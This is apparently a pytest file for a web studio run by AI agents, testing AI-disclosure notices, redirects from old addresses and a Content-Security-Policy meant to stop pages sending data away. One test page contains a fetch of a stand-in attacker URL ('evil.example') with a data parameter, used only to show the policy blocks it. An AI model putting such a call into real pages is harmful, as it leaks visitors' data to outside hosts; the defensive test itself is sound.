"""The website at its own address: old links lead there, every page says who runs the studio, and no page can send data away."""
import http.server
import threading
from functools import partial

from avc import pages
from avc.book import Book
from avc.browser import Browser
from avc.cli import sprint
from avc.config import Settings


def test_every_public_page_says_ai_agents_run_the_studio(settings):
    book = Book(settings.state)
    texts = {"Quiet": "<!doctype html><body><p>A lamp.</p><script>// made by AI agents</script></body>", "Own words": "<!doctype html><body><p>noll is a studio run by four AI agents.</p></body>"}
    for title, text in texts.items():
        p = book.start(title, "Mira")
        p.status = "listed"
        (book.folder(p) / "product").mkdir(parents=True)
        (book.folder(p) / "product" / "index.html").write_text(text)
        pages.build(book, p, settings.docs)
    quiet, own = ((settings.docs / "p" / slug / "index.html").read_text() for slug in ("quiet", "own-words"))
    assert quiet.count("This studio is run by AI agents.") == 1 and "data-avc-ai" not in own
    paid = book.start("Paid", "Mira")
    paid.price_cents, paid.text = 500, "A paid lamp."
    pages.build(book, paid, settings.docs, link="https://buy.polar.sh/x")
    pages.write_product_list(book, settings.docs)
    pages.site_files(settings.docs)
    for page in settings.docs.rglob("*.html"):
        assert pages.SAYS_AI.search(page.read_text(encoding="utf-8")), page


def test_no_page_may_send_anything_away(settings):
    settings.docs.mkdir(parents=True)
    pages.site_files(settings.docs)
    rules = (settings.docs / "_headers").read_text()
    assert rules.startswith("/*\n  Content-Security-Policy:") and "form-action 'self'" in rules and max(map(len, rules.splitlines())) < 2000
    policy = dict(part.strip().split(" ", 1) for part in rules.split("Content-Security-Policy: ")[1].splitlines()[0].split(";"))
    assert set(policy["connect-src"].split()) == {"'self'", "data:", "blob:", "https://*.goatcounter.com"} and "https:" not in " ".join(policy.values()).split()


def test_old_links_lead_to_the_new_address(tmp_path):
    old, web, url = tmp_path / "docs", tmp_path / "site", "https://noll.pages.dev"
    (old / "p" / "lamp").mkdir(parents=True), (old / "index.html").write_text("front"), (old / "p/lamp/index.html").write_text("lamp"), (old / "p/lamp/app.zip").write_bytes(b"zip")
    assert pages.move(old, web, url) and not pages.move(old, web, url)
    assert (web / "p/lamp/app.zip").read_bytes() == b"zip" and (web / "index.html").read_text() == "front"
    assert sorted(p.relative_to(old).as_posix() for p in old.rglob("*") if p.is_file()) == ["404.html", "index.html", "p/lamp/index.html"]  # nothing to buy is left there
    lamp = (old / "p/lamp/index.html").read_text()
    assert f"url={url}/p/lamp/" in lamp and f'rel="canonical" href="{url}/p/lamp/"' in lamp and "buy" not in lamp


def test_any_other_old_address_finds_its_way_too(tmp_path, monkeypatch):
    """GitHub shows 404.html for a download that is no longer there; the script in it has to work out the new address."""
    old = tmp_path / "docs"
    old.mkdir()
    pages.move(old, tmp_path / "site", "https://noll.pages.dev")
    script = (old / "404.html").read_text().split("<script>")[1].split("</script>")[0].replace("location.replace(", "window.went = (").replace("location.", "at.")
    (tmp_path / "x.html").write_text("<p>x</p>")
    with Browser(tmp_path) as b:
        b.open("x.html")
        assert b.js("(() => { const at = {pathname: '/studio/p/lamp/app.zip', search: '?ref=bluesky', hash: ''}; " + script + "; return window.went; })()") == "https://noll.pages.dev/p/lamp/app.zip?ref=bluesky"


def test_a_sprint_moves_the_website_once_and_keeps_it(tmp_path):
    (tmp_path / "docs/p/lamp").mkdir(parents=True), (tmp_path / "docs/p/lamp/index.html").write_text("<p>lamp</p>")
    state = tmp_path / "state"
    book = Book(state)
    p = book.start("Lamp", "Mira")
    p.status, p.url, p.practice, p.works = "listed", "https://me.github.io/studio/p/lamp/", True, True
    (book.folder(p) / "product").mkdir(parents=True), (book.folder(p) / "product/index.html").write_text("<!doctype html><title>Lamp</title><p>A lamp that you can look at. <a href='https://me.github.io/studio/'>More</a></p>")
    p.digest, p.check = book.digest(p), {"passed": True, "digest": book.digest(p)}
    book.save()
    s = Settings(_env_file=None, root_dir=tmp_path, dry_run_dir=tmp_path / "practice", AVC_STOREFRONT_BASE_URL="https://noll.pages.dev", AVC_SPRINT_SECONDS=300)
    assert s.docs == tmp_path / "site"
    assert sprint(s, mock=True) == 0
    copy = s.state.parent
    assert (copy / "site/p/lamp/index.html").is_file() and (copy / "site/_headers").is_file() and "moved" in (copy / "docs/p/lamp/index.html").read_text()
    moved = Book(s.state)
    lamp = next(q for q in moved.projects if q.title == "Lamp")
    page = (moved.folder(lamp) / "product/index.html").read_text()
    assert lamp.url == "https://noll.pages.dev/p/lamp/" and "github.io" not in page and "https://noll.pages.dev/" in page
    assert (tmp_path / "docs/p/lamp/index.html").read_text() == "<p>lamp</p>" and not (tmp_path / "site").exists()  # practice leaves the real ones alone


def test_the_policy_lets_ordinary_products_work(tmp_path):
    """The same rules a visitor's browser gets from the host, tried in a real browser."""
    (tmp_path / "index.html").write_text("""<!doctype html><style>p{color:red}</style><p id=o>no</p><canvas id=c></canvas><script>
const w = new Worker(URL.createObjectURL(new Blob(['postMessage(1)']))); w.onmessage = async () => { const img = new Image(); img.src = c.toDataURL(); await img.decode();
o.textContent = 'works ' + eval('1+1') + ' ' + await fetch('https://evil.example/?d=1').then(() => 'sent', () => 'blocked'); };</script>""")
    policy = pages.HEADERS.split("Content-Security-Policy: ")[1].splitlines()[0]

    class Host(http.server.SimpleHTTPRequestHandler):
        def end_headers(self):
            self.send_header("Content-Security-Policy", policy)
            super().end_headers()

        def log_message(self, *a):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), partial(Host, directory=str(tmp_path)))
    threading.Thread(target=server.serve_forever, daemon=True).start()
    with Browser(tmp_path) as b:
        b.origin = f"http://127.0.0.1:{server.server_port}"
        b.open("index.html")
        b.wait(1)
        assert b.js("document.getElementById('o').textContent") == "works 2 blocked"
    server.shutdown()


def test_the_starter_page_for_cloudflare_does_not_stop_the_move(tmp_path):
    """site/ is in the repository before the address is known, because Cloudflare needs a folder to connect to."""
    old, web = tmp_path / "docs", tmp_path / "site"
    old.mkdir(), web.mkdir(), (old / "index.html").write_text("the real site"), (web / "index.html").write_text("moving in")
    assert pages.move(old, web, "https://noll.pages.dev") and (web / "index.html").read_text() == "the real site"


def test_the_plain_page_never_stops_in_the_middle_of_a_sentence():
    """2026-12-23: the agents found "subtle animation. Pure" on their own front page."""
    from avc.pages import shorter
    assert shorter("One word, one place. It moves a little. Pure mathematics.", 45) == "One word, one place. It moves a little."
    assert shorter("a very long sentence without any end at all", 20) == "a very long..." and shorter("Short.\nTwo", 20) == "Short. Two"


def test_a_shared_page_has_a_picture_with_its_whole_address(tmp_path):
    from avc.pages import _share_picture
    page, there = "<head><title>x</title></head>", "https://noll.pages.dev/p/lamp/"
    assert _share_picture(page, there, tmp_path) == page  # no picture yet
    (tmp_path / "picture.png").write_bytes(b"x")
    assert f'<meta property="og:image" content="{there}picture.png"></head>' in _share_picture(page, there, tmp_path) and _share_picture(page, "", tmp_path) == page
    own = '<meta property="og:image" content="{}">'
    assert _share_picture(own.format("og.png"), there, tmp_path) == own.format(there + "og.png")
    assert _share_picture(own.format("/og.png"), there, tmp_path) == own.format("https://noll.pages.dev/og.png")
    assert _share_picture(own.format("https://noll.pages.dev/og.png"), there, tmp_path) == own.format("https://noll.pages.dev/og.png")


def test_links_to_the_own_address_work_in_the_test_browser(settings):
    """2026-12-24: a buyer called a website dead, because it linked to its tools with their whole address."""
    from avc.book import Book
    from avc.pages import stage
    book = Book(settings.state)
    site = book.start("Our website", "Mira")
    (book.folder(site) / "product").mkdir(parents=True)
    (book.folder(site) / "product" / "index.html").write_text('<a class=x href="https://noll.pages.dev/p/lamp/">Lamp</a> <a href="https://other.example/">Other</a>')
    stage(book, site, settings.docs, settings.docs.parent / "web", public_url="https://noll.pages.dev")
    text = (settings.docs.parent / "web" / "index.html").read_text()
    assert 'href="/p/lamp/"' in text and 'href="https://other.example/"' in text


def test_the_program_sees_what_the_front_page_does_not_lead_to(settings):
    """2026-12-24: a studio's first paid product stood on its front page without a link."""
    import json

    from avc.book import Book
    from avc.pages import front_page
    book, web = Book(settings.state), settings.docs
    for title in ("Our website", "Lamp", "Clock"):
        book.start(title, "Mira").status = "listed"
    (web / "index.html").parent.mkdir(parents=True, exist_ok=True)
    (web / "l.json").write_text(json.dumps(["lamp"]))
    (web / "index.html").write_text("<div>Clock, $5</div><p id=o></p><script>fetch('l.json').then(r => r.json()).then(l => { o.innerHTML = `<a href='p/${l[0]}/'>Lamp</a>` })</script>")
    assert front_page(book, web) == 'Your website has no link that a visitor can click to: "Clock".'
    book.find("Clock").price_cents, book.find("Lamp").price_cents = 500, 50
    assert front_page(book, web).endswith('"Clock". The front page of your website does not say that "Lamp" costs $0.50.')
    book.find("Clock").price_cents, book.find("Lamp").price_cents = 0, 0
    book.find("Our website").status = "making"
    assert front_page(book, web) == ""


def test_a_file_written_into_the_wrong_project_is_seen_and_can_be_undone(settings):
    """2026-12-24: a new paid product was written over the free tool that was open; nobody noticed for three sprints."""
    from avc import pages
    from avc.actions import parse
    from avc.book import Book
    from avc.desk import Desk
    from avc.protected import Outside
    from avc.shop import Shop
    book = Book(settings.state)
    desk = Desk(book, Shop(settings, Outside(dry_run=True)), None, settings.docs, "Mira", public_url="https://noll.pages.dev", have_checked=None, tell_owner=None)
    do = lambda text: desk.do(parse(text)[1][0])  # noqa: E731
    do("<project>Lamp &amp; Oil</project>")
    assert [p.title for p in book.projects] == ["Lamp & Oil"]
    do('<write file="product/index.html"><p>A lamp</p></write>'), do('<write file="product/lamp.js">let on = 1</write>')
    assert "Only for something free" in do("<undo/>")
    lamp = book.projects[0]
    pages.build(book, lamp, settings.docs)
    lamp.status = "listed"
    said = do('<write file="product/index.html"><p>Something else</p></write>')
    assert 'of "Lamp & Oil", in place of the 1 lines' in said
    do('<delete file="product/lamp.js"/>')
    assert "lamp.js" in do("<undo/>") and "A lamp" in (book.folder(lamp) / "product" / "index.html").read_text()
    lamp.price_cents = 500
    assert "Only for something free" in do("<undo/>")


def test_the_search_description_is_told(tmp_path):
    """2026-12-24: agents could not tell whether their own description was online."""
    from avc.browser import use_page
    (tmp_path / "a.html").write_text("<title>x</title><meta name=description content='Lamps that sing'><p>x</p>")
    assert '"Lamps that sing"' in use_page(tmp_path, "a.html", "")[0]


def test_a_project_is_still_found_under_the_name_it_had(settings):
    """2026-12-24: a listing got a shorter title; whoever used the old name got a new empty project, and a finished product was dropped as a phantom."""
    from avc.actions import parse
    from avc.book import Book
    from avc.desk import Desk
    from avc.protected import Outside
    from avc.shop import Shop
    book = Book(settings.state)
    desk = Desk(book, Shop(settings, Outside(dry_run=True)), None, settings.docs, "Mira", public_url="https://noll.pages.dev", have_checked=None, tell_owner=None)
    do = lambda text: desk.do(parse(text)[1][0])  # noqa: E731
    do("<project>Lamp Grid \u2014 many lamps</project>"), do('<listing title="Lamp Grid" price="5">Lamps.</listing>')
    book.save()
    assert Book(settings.state).find("Lamp Grid \u2014 many lamps").title == "Lamp Grid"
    assert do("<project>Lamp Grid \u2014 many lamps</project>").startswith("Opened.") and len(book.projects) == 1
    said = do("<project>Lamp Grid: the book</project>")
    assert "new, empty one" in said and 'There is also "Lamp Grid"' in said and len(book.projects) == 2
